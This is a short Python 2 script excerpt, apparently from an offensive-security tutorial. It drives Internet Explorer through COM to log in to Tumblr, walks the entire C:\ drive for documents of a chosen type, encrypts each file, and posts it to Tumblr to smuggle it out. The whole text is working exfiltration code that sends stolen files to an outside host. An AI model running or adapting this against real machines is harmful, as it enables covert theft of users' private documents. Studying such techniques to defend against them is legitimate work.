def exfiltrate(document_path):
  ie = win32com.client.Dispatch("InternetExplorer.Application")
  ie.Visible = 1
  # head to tumblr and login
  ie.Navigate("http://www.tumblr.com/login")
  wait_for_browser(ie)
  print "Logging in..."
  login_to_tumblr(ie)
  print "Logged in...navigating"
  ie.Navigate("https://www.tumblr.com/new/text")
  wait_for_browser(ie)
  # encrypt the file
  title,body = encrypt_post(document_path)
  print "Creating new post..."
  post_to_tumblr(ie,title,body)
  print "Posted!"
  # destroy the IE instance
  ie.Quit()
  ie = None
  return
  
# main loop for document discovery
# NOTE: no tab for first line of code below
for parent, directories, filenames in os.walk("C:\\"):
  for filename in fnmatch.filter(filenames,"*%s" % doc_type):
    document_path = os.path.join(parent,filename)
    print "Found: %s" % document_path
    exfiltrate(document_path)
    raw_input("Continue?")
